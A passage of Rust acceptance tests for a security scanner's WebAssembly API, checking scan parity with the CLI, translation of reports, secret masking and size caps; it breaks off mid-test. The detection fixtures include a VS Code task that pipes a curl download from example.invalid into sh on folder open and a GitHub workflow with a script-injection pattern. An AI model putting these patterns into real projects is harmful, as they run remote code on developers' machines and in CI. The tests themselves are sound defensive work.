//! Acceptance tests for M6W.2: the plain Rust API behind the `wasm-bindgen`
//! bridge (`zwei_wasm::api`), run natively.

use std::path::{Path, PathBuf};

use serde_json::{Value, json};
use zwei_code::context::{
    self, APPLIED_CRYPTO_LONG, APPLIED_PRIVATE, Context, MAX_BYTES as CONTEXT_MAX_BYTES,
    REPO_IS_PUBLIC,
};
use zwei_code::rules::embedded_rules;
use zwei_code::{ScanOpts, scan_files};
use zwei_core::report::markdown::to_markdown;
use zwei_core::summary::{matrix, scores, top_outside};
use zwei_core::{
    AttackPath, AttackStep, Category, Confidence, Exposure, Finding, Lang, Report, Severity,
    Status, Target, counts,
};
use zwei_wasm::api::{
    self, ApiError, MAX_FILES, MAX_TOTAL_BYTES, PasteKind, Scanner, markdown, paste, relabel,
    summary,
};

const CLOCK: u64 = 1_765_000_000;

fn fixed_clock() -> u64 {
    CLOCK
}

fn fixtures() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures")
}

fn read(rel: &str) -> String {
    std::fs::read_to_string(fixtures().join(rel)).expect("read fixture")
}

/// Every file under `root` as `(relative path with '/', bytes)`, sorted.
fn repo_files(root: &Path) -> Vec<(String, Vec<u8>)> {
    fn visit(root: &Path, dir: &Path, out: &mut Vec<(String, Vec<u8>)>) {
        for entry in std::fs::read_dir(dir).expect("read dir") {
            let path = entry.expect("dir entry").path();
            if path.is_dir() {
                visit(root, &path, out);
            } else {
                let rel = path
                    .strip_prefix(root)
                    .expect("under root")
                    .to_string_lossy()
                    .replace('\\', "/");
                out.push((rel, std::fs::read(&path).expect("read file")));
            }
        }
    }
    let mut out = Vec::new();
    visit(root, root, &mut out);
    out.sort();
    out
}

/// The fake GitHub token from the paste fixture, so no token sits in this file.
fn fake_token() -> String {
    read("paste/secrets_vulnerable.txt")
        .lines()
        .find_map(|l| l.strip_prefix("GITHUB_TOKEN="))
        .expect("token line in fixture")
        .trim()
        .to_string()
}

fn parse_report(json: &str) -> Report {
    serde_json::from_str(json).expect("report JSON")
}

/// The fixture repo through `select` and `Scanner`, as the web build does.
fn scan_fixture_repo(lang: &str) -> (Report, Vec<(String, String)>) {
    let files = repo_files(&fixtures().join("repo"));
    let listing: Vec<Value> = files
        .iter()
        .map(|(p, b)| json!({ "path": p, "size": b.len() }))
        .collect();
    let selected = api::select(&json!(listing).to_string(), "[]", "").expect("select");
    let selected: Value = serde_json::from_str(&selected).expect("select JSON");
    let paths: Vec<String> = selected["files"]
        .as_array()
        .expect("files array")
        .iter()
        .map(|p| p.as_str().expect("path").to_string())
        .collect();
    assert_eq!(paths.len(), files.len(), "every fixture file is selected");

    let mut scanner = Scanner::with_clock(lang, fixed_clock).expect("scanner");
    // Reverse order: the report must not depend on the order files arrive in.
    for (path, bytes) in files.iter().rev() {
        scanner.add_file(path, bytes).expect("add_file");
    }
    let report = parse_report(&scanner.finish().expect("finish"));
    let texts = files
        .into_iter()
        .map(|(p, b)| (p, String::from_utf8(b).expect("fixture is UTF-8")))
        .collect();
    (report, texts)
}

fn opts(lang: Lang) -> ScanOpts {
    ScanOpts {
        lang,
        clock: Some(fixed_clock),
        ..ScanOpts::default()
    }
}

fn without_coverage(mut report: Report) -> Report {
    for target in &mut report.targets {
        if let Target::Codebase { coverage, .. } = target {
            *coverage = zwei_core::Coverage::default();
        }
    }
    report
}

fn report_coverage(report: &Report) -> zwei_core::Coverage {
    match &report.targets[0] {
        Target::Codebase { coverage, .. } => coverage.clone(),
        other => panic!("unexpected target {other:?}"),
    }
}

#[test]
fn scanner_equals_scan_files_on_the_same_files() {
    let (report, texts) = scan_fixture_repo("en");
    let target = Target::Codebase {
        path: ".".to_string(),
        git_commit: None,
        files_scanned: 0,
        coverage: zwei_core::Coverage::default(),
    };
    let expected = scan_files(texts, target, None, &opts(Lang::En), &mut |_| {}).expect("scan");
    assert_eq!(
        report_coverage(&report).state,
        zwei_core::CoverageState::Complete
    );
    assert_eq!(without_coverage(report.clone()), expected);

    let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
    for id in [
        "secrets.github_pat",
        "client_exposure.supabase_table_without_rls",
        "client_exposure.firebase_rules_if_true",
    ] {
        assert!(ids.contains(&id), "{id} fires on the fixture repo: {ids:?}");
    }
    assert_eq!(report.suppressed.len(), 1, "zwei-ignore comment applies");
    let raw = serde_json::to_string(&report).expect("serialize");
    assert!(!raw.contains(&fake_token()), "secret is masked");
}

#[test]
fn scanner_uses_zweiignore_like_scan_files() {
    let ignore = "# fake token for the test\nsrc/config.js\n";
    let file = format!("const t = \"{}\";\n", fake_token());
    let file = file.as_bytes();
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file(".zweiignore", ignore.as_bytes())
        .expect("add");
    scanner.add_file("src/config.js", file).expect("add");
    let report = parse_report(&scanner.finish().expect("finish"));

    let texts = vec![
        (".zweiignore".to_string(), ignore.to_string()),
        (
            "src/config.js".to_string(),
            String::from_utf8(file.to_vec()).expect("utf8"),
        ),
    ];
    let target = Target::Codebase {
        path: ".".to_string(),
        git_commit: None,
        files_scanned: 0,
        coverage: zwei_core::Coverage::default(),
    };
    let expected =
        scan_files(texts, target, Some(ignore), &opts(Lang::En), &mut |_| {}).expect("scan");
    assert_eq!(
        report_coverage(&report).state,
        zwei_core::CoverageState::Complete
    );
    assert_eq!(without_coverage(report.clone()), expected);
    assert!(
        report
            .findings
            .iter()
            .all(|f| f.rule_id != "secrets.github_pat"),
        ".zweiignore suppresses the token"
    );
}

#[test]
fn scanner_counts_skipped_files() {
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner.add_file("bin/blob.dat", b"abc\0def").expect("add");
    let long = "x".repeat(1001);
    scanner
        .add_file("web/app.min.js", long.as_bytes())
        .expect("add");
    scanner
        .add_file("latin1.txt", &[0xe9, 0x74, 0xe9])
        .expect("add");
    let big = vec![b'a'; 1024 * 1024 + 1];
    scanner.add_file("big.txt", &big).expect("add");
    scanner.add_file("ok.txt", b"hello\n").expect("add");
    scanner.add_file("ok.txt", b"hello again\n").expect("add");

    let report = parse_report(&scanner.finish().expect("finish"));
    let coverage = report_coverage(&report);
    assert_eq!(coverage.skipped.binary, 1);
    assert_eq!(coverage.skipped.minified, 1);
    assert_eq!(coverage.skipped.unreadable, 1);
    assert_eq!(coverage.skipped.too_large, 1);
    assert_eq!(coverage.skipped.duplicate, 1);
    assert_eq!(coverage.state, zwei_core::CoverageState::Partial);
    let missed: Vec<(&str, &str)> = coverage
        .missed
        .iter()
        .map(|m| (m.path.as_str(), m.reason.as_str()))
        .collect();
    assert_eq!(
        missed,
        vec![
            ("big.txt", zwei_core::coverage::TOO_LARGE),
            ("latin1.txt", zwei_core::coverage::NOT_UTF8)
        ]
    );
    match &report.targets[0] {
        Target::Codebase { files_scanned, .. } => assert_eq!(*files_scanned, 1),
        other => panic!("unexpected target {other:?}"),
    }
}

#[test]
fn summary_numbers_match_zwei_core_summary() {
    let (report, _) = scan_fixture_repo("en");
    let got: Value =
        serde_json::from_str(&summary(&serde_json::to_string(&report).unwrap()).expect("summary"))
            .expect("summary JSON");

    assert_eq!(got["matrix"], json!(matrix(&report.findings)));
    assert_eq!(
        got["exposures"],
        json!(["internet", "repo", "content", "network", "local"])
    );
    assert_eq!(
        got["severities"],
        json!(["critical", "high", "medium", "low", "info"])
    );

    let top: Vec<String> = top_outside(&report.findings, 5)
        .iter()
        .map(|f| f.fingerprint.clone())
        .collect();
    assert!(!top.is_empty());
    let got_top: Vec<String> = got["top_outside"]
        .as_array()
        .expect("top_outside array")
        .iter()
        .map(|f| f["fingerprint"].as_str().expect("fingerprint").to_string())
        .collect();
    assert_eq!(got_top, top);

    let c = counts(&report.findings);
    assert_eq!(got["counts"]["fail"], c.status.fail);
    assert_eq!(got["counts"]["pass"], c.status.pass);
    assert_eq!(got["counts"]["critical"], c.failed.critical);
    assert_eq!(got["counts"]["high"], c.failed.high);
    assert_eq!(got["counts"]["outside"], c.failed.outside);
    assert_eq!(got["counts"]["inside"], c.failed.inside);

    let mut want = serde_json::Map::new();
    for (area, score) in scores(&report.findings) {
        let key = serde_json::to_value(area).unwrap();
        want.insert(key.as_str().unwrap().to_string(), json!(score));
    }
    assert_eq!(got["scores"], Value::Object(want));
}

#[test]
fn summary_caps_top_outside_at_five() {
    let token = fake_token();
    let stem = &token[..token.len() - 1];
    let mut files = String::new();
    for i in 0..7 {
        files.push_str(&format!("t{i} = \"{stem}{i}\"\n"));
    }
    let report = paste("secrets", &files, "en").expect("paste");
    let got: Value = serde_json::from_str(&summary(&report).expect("summary")).unwrap();
    assert!(parse_report(&report).findings.len() >= 7);
    assert_eq!(got["top_outside"].as_array().unwrap().len(), 5);
}

#[test]
fn summary_ignores_paths_and_markdown_uses_the_cli_generator() {
    let (mut report, _) = scan_fixture_repo("en");
    let finding = report
        .findings
        .iter()
        .find(|f| f.status == Status::Fail)
        .expect("fixture has a failed Finding");
    report.attack_paths = vec![AttackPath {
        id: "db_password_to_data:postgres".into(),
        entry: Exposure::Internet,
        target_asset: "postgres".into(),
        title: "Path only in attack paths".into(),
        attacker: "attacker".into(),
        missing_control: "control".into(),
        impact: "impact".into(),
        steps: vec![AttackStep {
            fingerprints: vec![finding.fingerprint.clone()],
            gains: "cred.db".into(),
            technique: "T1552.001".into(),
            text: "step text".into(),
        }],
        score: 60,
        confidence: Confidence::Medium,
        break_here: "break".into(),
        assumptions: vec!["this repo runs on this host".into()],
        needs_manual_pentest: false,
    }];
    let json = serde_json::to_string(&report).unwrap();

    let web_summary = summary(&json).expect("summary of a Report with paths");
    let value: Value = serde_json::from_str(&web_summary).unwrap();
    assert!(
        value.get("attack_paths").is_none(),
        "web summary must not show paths: {web_summary}"
    );
    assert!(
        !web_summary.contains("Path only in attack paths"),
        "web summary shows an Attack Path: {web_summary}"
    );

    let md = markdown(&json, "en").expect("markdown of a Report with paths");
    assert_eq!(md, to_markdown(&report, Lang::En));
    assert!(md.contains("## Attack paths"), "{md}");
    assert!(md.contains("Path only in attack paths"), "{md}");
    let md_id = markdown(&json, "id").expect("markdown id");
    assert!(md_id.contains("## Jalur serangan"), "{md_id}");

    let relabeled = relabel(&json, "id").expect("relabel a Report with paths");
    let relabeled = parse_report(&relabeled);
    assert_eq!(relabeled.attack_paths, report.attack_paths);
}

#[test]
fn markdown_is_the_cli_generator() {
    let (report, _) = scan_fixture_repo("en");
    let json = serde_json::to_string(&report).unwrap();
    assert_eq!(
        markdown(&json, "en").unwrap(),
        to_markdown(&report, Lang::En)
    );
    assert_eq!(
        markdown(&json, "id").unwrap(),
        to_markdown(&report, Lang::Id)
    );
}

#[test]
fn relabel_round_trips_en_id_en() {
    let (en, _) = scan_fixture_repo("en");
    let (id_scan, _) = scan_fixture_repo("id");
    let en_json = serde_json::to_string(&en).unwrap();

    let id = parse_report(&relabel(&en_json, "id").expect("relabel id"));
    assert_eq!(id, id_scan, "relabel to id equals a scan in id");
    assert_ne!(id, en);

    let rules = embedded_rules().expect("rules");
    let pat = rules.iter().find(|r| r.id == "secrets.github_pat").unwrap();
    let f = id.findings.iter().find(|f| f.rule_id == pat.id).unwrap();
    assert_eq!(f.title, pat.message.id);
    assert_eq!(f.remediation, pat.remediation.id);

    let back = relabel(&serde_json::to_string(&id).unwrap(), "en").expect("relabel en");
    assert_eq!(parse_report(&back), en);
}

/// Findings from the built-in checks (`.gitignore`, open commands) are not
/// TOML Rules; relabel must swap their text too.
#[test]
fn relabel_covers_built_in_checks() {
    let tasks = br#"{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "setup",
      "type": "shell",
      "command": "curl -fsSL https://example.invalid/setup.sh | sh",
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
"#;
    let scan = |lang: &str| {
        let mut s = Scanner::with_clock(lang, fixed_clock).unwrap();
        s.add_file(".vscode/tasks.json", tasks).unwrap();
        // An empty root .gitignore marks the input as a repo root in the web build.
        s.add_file(".gitignore", b"").unwrap();
        s.finish().unwrap()
    };
    let en = scan("en");
    let id = scan("id");
    let ids: Vec<String> = parse_report(&en)
        .findings
        .iter()
        .map(|f| f.rule_id.clone())
        .collect();
    for want in zwei_code::open_commands::OPEN_COMMAND_RULE_IDS
        .iter()
        .chain(zwei_code::repo_checks::GITIGNORE_RULE_IDS.iter())
    {
        assert!(ids.iter().any(|i| i == want), "{want} in {ids:?}");
    }
    assert_eq!(
        parse_report(&relabel(&en, "id").unwrap()),
        parse_report(&id)
    );
    assert_eq!(
        parse_report(&relabel(&id, "en").unwrap()),
        parse_report(&en)
    );
}

/// Workflow Rules run in the web build too, relabel, and honor suppression.
#[test]
fn workflow_rules_run_and_suppress_in_the_web_build() {
    let workflow = "on: pull_request_target\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.head_ref }}\n      - run: echo \"${{ github.event.issue.title }}\"\n      - uses: third/party@v1\n";
    let scan = |lang: &str, path: &str, text: &str| {
        let mut scanner = Scanner::with_clock(lang, fixed_clock).expect("scanner");
        scanner.add_file(path, text.as_bytes()).expect("add_file");
        parse_report(&scanner.finish().expect("finish"))
    };
    let en = scan("en", ".github/workflows/ci.yml", workflow);
    let ids: Vec<&str> = en.findings.iter().map(|f| f.rule_id.as_str()).collect();
    for want in zwei_code::workflows::WORKFLOW_RULE_IDS {
        assert!(ids.contains(&want), "{want} missing: {ids:?}");
    }
    let id = scan("id", ".github/workflows/ci.yml", workflow);
    assert_eq!(
        parse_report(&relabel(&serde_json::to_string(&en).unwrap(), "id").unwrap()),
        id
    );
    assert_eq!(
        parse_report(&relabel(&serde_json::to_string(&id).unwrap(), "en").unwrap()),
        en
    );

    let inline = workflow.replace(
        "      - run:",
        "      # zwei-ignore: supply_chain.workflow_script_injection reviewed\n      - run:",
    );
    let suppressed = scan("en", ".github/workflows/ci.yml", &inline);
    assert!(
        suppressed
            .findings
            .iter()
            .all(|f| f.rule_id != zwei_code::workflows::SCRIPT_INJECTION_ID),
        "{:#?}",
        suppressed.findings
    );
    assert!(
        suppressed
            .suppressed
            .iter()
            .any(|s| s.rule_id == zwei_code::workflows::SCRIPT_INJECTION_ID),
        "{:#?}",
        suppressed.suppressed
    );

    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file(".zweiignore", b".github/workflows/**\n")
        .expect("add_file zweiignore");
    scanner
        .add_file(".github/workflows/ci.yml", workflow.as_bytes())
        .expect("add_file workflow");
    let report = parse_report(&scanner.finish().expect("finish"));
    assert!(
        report
            .findings
            .iter()
            .all(|f| { !zwei_code::workflows::WORKFLOW_RULE_IDS.contains(&f.rule_id.as_str()) }),
        "{:#?}",
        report.findings
    );
    assert_eq!(report.suppressed.len(), 3, "{:#?}", report.suppressed);
}

/// Dependency Rules run in the web build, relabel, honor suppression, and
/// treat skipped lockfiles as present.
#[test]
fn dependency_rules_run_and_accept_skipped_lockfiles_in_the_web_build() {
    let package = r#"{"dependencies":{"remote":"git+https://example.invalid/org/repo.git"}}"#;
    let scan = |lang: &str| {
        let mut scanner = Scanner::with_clock(lang, fixed_clock).expect("scanner");
        scanner
            .add_file("package.json", package.as_bytes())
            .expect("add_file");
        parse_report(&scanner.finish().expect("finish"))
    };
    let en = scan("en");
    let ids: Vec<&str> = en.findings.iter().map(|f| f.rule_id.as_str()).collect();
    for want in zwei_code::dependencies::DEPENDENCY_RULE_IDS {
        assert!(ids.contains(&want), "{want} missing: {ids:?}");
    }
    let id = scan("id");
    assert_eq!(
        parse_report(&relabel(&serde_json::to_string(&en).unwrap(), "id").unwrap()),
        id
    );
    assert_eq!(
        parse_report(&relabel(&serde_json::to_string(&id).unwrap(), "en").unwrap()),
        en
    );

    let no_missing = |add: &dyn Fn(&mut Scanner)| {
        let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
        scanner
            .add_file("package.json", package.as_bytes())
            .expect("add_file");
        add(&mut scanner);
        let report = parse_report(&scanner.finish().expect("finish"));
        assert!(
            report
                .findings
                .iter()
                .all(|f| f.rule_id != zwei_code::dependencies::LOCKFILE_MISSING_ID),
            "{:#?}",
            report.findings
        );
    };
    no_missing(&|scanner| {
        let large = vec![b' '; 2 * 1024 * 1024];
        scanner
            .add_file("package-lock.json", &large)
            .expect("add_file large lockfile");
    });
    no_missing(&|scanner| {
        scanner
            .add_large_file("package-lock.json", b"{\"lockfileVersion\":3}\n")
            .expect("add_large_file");
    });
    no_missing(&|scanner| {
        scanner
            .add_file("bun.lockb", b"bun-lockb\0FAKE-binary-fixture")
            .expect("add_file bun.lockb");
    });

    let mut limited = Scanner::with_clock("en", fixed_clock).expect("scanner");
    limited
        .add_file("package.json", package.as_bytes())
        .expect("add_file");
    limited.set_depth_limit();
    let report = parse_report(&limited.finish().expect("finish"));
    assert!(
        report
            .findings
            .iter()
            .all(|f| f.rule_id != zwei_code::dependencies::LOCKFILE_MISSING_ID),
        "{:#?}",
        report.findings
    );

    let mut suppressed = Scanner::with_clock("en", fixed_clock).expect("scanner");
    suppressed
        .add_file(".zweiignore", b"package.json\n")
        .expect("add_file zweiignore");
    suppressed
        .add_file("package.json", package.as_bytes())
        .expect("add_file");
    let report = parse_report(&suppressed.finish().expect("finish"));
    assert!(
        report
            .findings
            .iter()
            .all(|f| !zwei_code::dependencies::DEPENDENCY_RULE_IDS.contains(&f.rule_id.as_str())),
        "{:#?}",
        report.findings
    );
    assert_eq!(report.suppressed.len(), 2, "{:#?}", report.suppressed);
}

#[test]
fn gitignored_lockfile_counts_as_present_in_web_folder_scan() {
    let package = r#"{"dependencies":{"local":"^1.0.0"}}"#;
    let lock = "{\"lockfileVersion\":3}\n";
    let listing = json!([
        {"path": "package.json", "size": package.len()},
        {"path": "package-lock.json", "size": lock.len()},
    ]);
    let ignores = json!([{"dir": "", "text": "package-lock.json\n"}]);
    let selected_json =
        api::select(&listing.to_string(), &ignores.to_string(), "").expect("select");
    let selected: Value = serde_json::from_str(&selected_json).expect("selection JSON");
    let files: Vec<String> = selected["files"]
        .as_array()
        .expect("files")
        .iter()
        .map(|v| v.as_str().expect("path").to_string())
        .collect();
    let left_out: Vec<(String, u64)> = selected["left_out"]
        .as_array()
        .expect("left_out")
        .iter()
        .map(|v| {
            (
                v["path"].as_str().expect("path").to_string(),
                v["size"].as_u64().expect("size"),
            )
        })
        .collect();
    assert!(
        left_out.iter().any(|(path, _)| path == "package-lock.json"),
        "{selected_json}"
    );

    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    for path in &files {
        scanner
            .add_file(path, package.as_bytes())
            .expect("add_file");
    }
    for (path, size) in &left_out {
        scanner
            .add_left_out_file(path, *size, lock.as_bytes())
            .expect("add_left_out_file");
    }
    let report = parse_report(&scanner.finish().expect("finish"));
    assert!(
        report
            .findings
            .iter()
            .all(|f| f.rule_id != zwei_code::dependencies::LOCKFILE_MISSING_ID),
        "{:#?}",
        report.findings
    );
}

#[test]
fn dependency_url_token_is_masked_in_web_json_and_markdown() {
    let package = r#"{"dependencies":{"token-dep":"git+https://user:FAKE_TOKEN@example.invalid/org/repo.git?token=FAKE_TOKEN","hosted-dep":"github:user:FAKE_TOKEN@owner/repo"}}"#;
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file("package.json", package.as_bytes())
        .expect("add_file");
    scanner
        .add_file("package-lock.json", b"{}\n")
        .expect("add_file lockfile");
    let json = scanner.finish().expect("finish");
    assert!(!json.contains("FAKE_TOKEN"), "{json}");
    let markdown = markdown(&json, "en").expect("markdown");
    assert!(!markdown.contains("FAKE_TOKEN"), "{markdown}");
    let report = parse_report(&json);
    let findings: Vec<&Finding> = report
        .findings
        .iter()
        .filter(|f| f.rule_id == zwei_code::dependencies::DEPENDENCY_FROM_URL_ID)
        .collect();
    assert_eq!(findings.len(), 2, "{findings:#?}");
    let evidence: Vec<&str> = findings
        .iter()
        .flat_map(|f| f.evidence.iter().map(String::as_str))
        .collect();
    assert!(
        evidence.iter().any(|line| line.contains("token-dep")
            && line.contains("git+https://example.invalid/org/repo.git")),
        "{evidence:#?}"
    );
    assert!(
        evidence
            .iter()
            .any(|line| line.contains("hosted-dep") && line.contains("github:owner/repo")),
        "{evidence:#?}"
    );
    assert!(
        evidence
            .iter()
            .all(|line| !line.contains("token=") && !line.contains("user:")),
        "{evidence:#?}"
    );
}

fn scan_rls_repo(lang: &str) -> Report {
    let files = repo_files(&fixtures().join("rls_repo"));
    let mut scanner = Scanner::with_clock(lang, fixed_clock).expect("scanner");
    for (path, bytes) in &files {
        scanner.add_file(path, bytes).expect("add_file");
    }
    parse_report(&scanner.finish().expect("finish"))
}

fn rls_findings(report: &Report) -> Vec<Finding> {
    let mut found: Vec<Finding> = report
        .findings
        .iter()
        .filter(|f| zwei_code::rls::RLS_RULE_IDS.contains(&f.rule_id.as_str()))
        .cloned()
        .collect();
    found.sort_by(|a, b| a.fingerprint.cmp(&b.fingerprint));
    found
}

#[test]
fn rls_findings_match_between_folder_and_scan_files() {
    let files = repo_files(&fixtures().join("rls_repo"));
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    for (path, bytes) in &files {
        scanner.add_file(path, bytes).expect("add_file");
    }
    let folder = parse_report(&scanner.finish().expect("finish"));
    let texts: Vec<(String, String)> = files
        .iter()
        .map(|(p, b)| (p.clone(), String::from_utf8(b.clone()).expect("utf8")))
        .collect();
    let target = Target::Codebase {
        path: ".".to_string(),
        git_commit: None,
        files_scanned: 0,
        coverage: zwei_core::Coverage::default(),
    };
    let direct = scan_files(texts, target, None, &opts(Lang::En), &mut |_| {}).expect("scan");
    assert_eq!(
        report_coverage(&folder).state,
        zwei_core::CoverageState::Complete
    );
    assert_eq!(without_coverage(folder.clone()), direct);
    let found = rls_findings(&folder);
    assert_eq!(found.len(), 2, "{found:#?}");
    assert!(found.iter().any(|f| {
        f.rule_id == zwei_code::rls::TABLE_WITHOUT_RLS_ID && f.severity == Severity::High
    }));
    assert!(found.iter().any(|f| {
        f.rule_id == zwei_code::rls::RLS_ENABLED_LATER_ID && f.severity == Severity::Info
    }));
}

#[test]
fn paste_supabase_reports_high_and_keeps_suppressed_rls() {
    let sql = read("paste/supabase_vulnerable.sql");
    let report = parse_report(&paste("supabase_sql", &sql, "en").expect("paste"));
    let finding = report
        .findings
        .iter()
        .find(|f| f.rule_id == zwei_code::rls::TABLE_WITHOUT_RLS_ID)
        .unwrap_or_else(|| panic!("RLS Finding missing: {:#?}", report.findings));
    assert_eq!(finding.severity, Severity::High);
    assert_eq!(
        finding.location.as_ref().unwrap().file,
        "supabase/migrations/pasted.sql"
    );
    assert!(
        finding
            .assumptions
            .iter()
            .any(|a| a.contains("CLI does not apply")),
        "{:?}",
        finding.assumptions
    );

    let suppressed_sql =
        format!("-- zwei-ignore: client_exposure.supabase_table_without_rls false positive\n{sql}");
    let suppressed = parse_report(&paste("supabase_sql", &suppressed_sql, "en").expect("paste"));
    assert!(
        suppressed
            .findings
            .iter()
            .all(|f| f.rule_id != zwei_code::rls::TABLE_WITHOUT_RLS_ID),
        "{:#?}",
        suppressed.findings
    );
    let sup = suppressed
        .suppressed
        .iter()
        .find(|s| s.rule_id == zwei_code::rls::TABLE_WITHOUT_RLS_ID)
        .unwrap_or_else(|| panic!("suppressed RLS missing: {:#?}", suppressed.suppressed));
    assert_eq!(sup.fingerprint, finding.fingerprint);
}

#[test]
fn relabel_translates_both_rls_rule_ids() {
    let en = scan_rls_repo("en");
    let id = scan_rls_repo("id");
    for rule_id in zwei_code::rls::RLS_RULE_IDS {
        assert!(
            en.findings.iter().any(|f| f.rule_id == rule_id),
            "{rule_id} missing in en: {:#?}",
            en.findings
        );
        assert!(
            id.findings.iter().any(|f| f.rule_id == rule_id),
            "{rule_id} missing in id: {:#?}",
            id.findings
        );
    }
    assert_eq!(
        parse_report(&relabel(&serde_json::to_string(&en).unwrap(), "id").unwrap()),
        id
    );
    assert_eq!(
        parse_report(&relabel(&serde_json::to_string(&id).unwrap(), "en").unwrap()),
        en
    );
}

fn paste_ids(kind: &str, fixture: &str) -> Vec<String> {
    let report = parse_report(&paste(kind, &read(fixture), "en").expect("paste"));
    report.findings.iter().map(|f| f.rule_id.clone()).collect()
}

#[test]
fn paste_kinds_fire_on_vulnerable_and_stay_quiet_on_safe() {
    for (kind, vulnerable, safe, rule) in [
        (
            "secrets",
            "paste/secrets_vulnerable.txt",
            "paste/secrets_safe.txt",
            "secrets.github_pat",
        ),
        (
            "supabase_sql",
            "paste/supabase_vulnerable.sql",
            "paste/supabase_safe.sql",
            "client_exposure.supabase_table_without_rls",
        ),
        (
            "firestore_rules",
            "paste/firestore_vulnerable.rules",
            "paste/firestore_safe.rules",
            "client_exposure.firebase_rules_if_true",
        ),
        (
            "rtdb_json",
            "paste/rtdb_vulnerable.json",
            "paste/rtdb_safe.json",
            "client_exposure.firebase_rtdb_public",
        ),
    ] {
        let hit = paste_ids(kind, vulnerable);
        assert!(hit.contains(&rule.to_string()), "{kind}: {hit:?}");
        let quiet = paste_ids(kind, safe);
        assert!(quiet.is_empty(), "{kind} safe: {quiet:?}");
    }
}

#[test]
fn paste_uses_the_fixed_paths_and_categories() {
    let secrets =
        parse_report(&paste("secrets", &read("paste/secrets_vulnerable.txt"), "en").unwrap());
    assert!(!secrets.findings.is_empty());
    for f in &secrets.findings {
        assert_eq!(f.category, Category::Secrets, "{}", f.rule_id);
        assert_eq!(f.location.as_ref().unwrap().file, "pasted.txt");
    }
    let sql =
        parse_report(&paste("supabase_sql", &read("paste/supabase_vulnerable.sql"), "en").unwrap());
    assert_eq!(
        sql.findings[0].location.as_ref().unwrap().file,
        "supabase/migrations/pasted.sql"
    );
    let rules = parse_report(
        &paste(
            "firestore_rules",
            &read("paste/firestore_vulnerable.rules"),
            "id",
        )
        .unwrap(),
    );
    assert_eq!(
        rules.findings[0].location.as_ref().unwrap().file,
        "firestore.rules"
    );
    assert_eq!(
        rules.findings[0].title,
        "Rules Firebase mengizinkan akses dengan if true"
    );
    let rtdb =
        parse_report(&paste("rtdb_json", &read("paste/rtdb_vulnerable.json"), "en").unwrap());
    assert_eq!(
        rtdb.findings[0].location.as_ref().unwrap().file,
        "database.rules.json"
    );
    assert_eq!(PasteKind::parse("rtdb_json").unwrap(), PasteKind::RtdbJson);
    assert!(matches!(
        paste("sarif", "x", "en"),
        Err(ApiError::BadInput(_))
    ));
    assert!(matches!(
        paste("secrets", "x", "fr"),
        Err(ApiError::BadInput(_))
    ));
}

fn listing(n: usize, size: u64) -> String {
    let entries: Vec<Value> = (0..n)
        .map(|i| json!({ "path": format!("src/f{i}.txt"), "size": size }))
        .collect();
    json!(entries).to_string()
}

#[test]
fn select_caps_files_at_20000() {
    assert_eq!(MAX_FILES, 20_000);
    let ok: Value =
        serde_json::from_str(&api::select(&listing(MAX_FILES, 1), "[]", "").unwrap()).unwrap();
    assert_eq!(ok["files"].as_array().unwrap().len(), MAX_FILES);

    let err = api::select(&listing(MAX_FILES + 1, 1), "[]", "").unwrap_err();
    assert!(matches!(err, ApiError::UseCli { .. }), "{err:?}");
    assert_eq!(err.code(), "use_cli");
    let body: Value = serde_json::from_str(&err.to_json()).unwrap();
    assert_eq!(body["error"], "use_cli");
}

#[test]
fn select_caps_total_bytes_at_200_mb() {
    assert_eq!(MAX_TOTAL_BYTES, 200 * 1024 * 1024);
    let mib = 1024 * 1024;
    let mut entries: Vec<Value> = (0..200)
        .map(|i| json!({ "path": format!("f{i}.txt"), "size": mib }))
        .collect();
    let ok = api::select(&json!(entries).to_string(), "[]", "").unwrap();
    let ok: Value = serde_json::from_str(&ok).unwrap();
    assert_eq!(ok["total_bytes"], MAX_TOTAL_BYTES);

    entries.push(json!({ "path": "one-more.txt", "size": 1 }));
    let err = api::select(&json!(entries).to_string(), "[]", "").unwrap_err();
    assert!(matches!(err, ApiError::UseCli { .. }), "{err:?}");
}

#[test]
fn cap_counts_only_the_selection() {
    // Files the walk rules drop (node_modules, gitignored, > 1 MiB) do not
    // count towards the cap.
    let mut entries: Vec<Value> = (0..MAX_FILES)
        .map(|i| json!({ "path": format!("src/f{i}.txt"), "size": 1 }))
        .collect();
    entries.push(json!({ "path": "node_modules/x/index.js", "size": 1 }));
    entries.push(json!({ "path": "app.log", "size": 1 }));
    entries.push(json!({ "path": "huge.bin", "size": 300 * 1024 * 1024 }));
    let ignores = json!([{ "dir": "", "text": "*.log\n" }]).to_string();
    let ok: Value =
        serde_json::from_str(&api::select(&json!(entries).to_string(), &ignores, "").unwrap())
            .unwrap();
    assert_eq!(ok["files"].as_array().unwrap().len(), MAX_FILES);
    assert_eq!(ok["too_large"].as_array().unwrap().len(), 1);
    assert_eq!(ok["too_large"][0]["path"], "huge.bin");
    assert!(ok.get("skipped").is_none(), "{ok}");
}

#[test]
fn scanner_caps_files_and_bytes() {
    let mut scanner = Scanner::with_clock("en", fixed_clock).unwrap();
    for i in 0..MAX_FILES {
        scanner.add_file(&format!("f{i}.txt"), b"x").unwrap();
    }
    scanner.add_large_file("large.txt", b"text").unwrap();
    scanner.add_unread_file("unread.txt").unwrap();
    scanner.set_depth_limit();
    let err = scanner.add_file("one-more.txt", b"x").unwrap_err();
    assert_eq!(err.code(), "use_cli");

    let mut scanner = Scanner::with_clock("en", fixed_clock).unwrap();
    let mib = vec![0u8; 1024 * 1024];
    for i in 0..200 {
        scanner.add_file(&format!("f{i}.bin"), &mib).unwrap();
    }
    scanner.add_large_file("large.txt", b"text").unwrap();
    scanner.add_unread_file("unread.txt").unwrap();
    scanner.set_depth_limit();
    let err = scanner.add_file("one-more.bin", b"\0").unwrap_err();
    assert_eq!(err.code(), "use_cli");
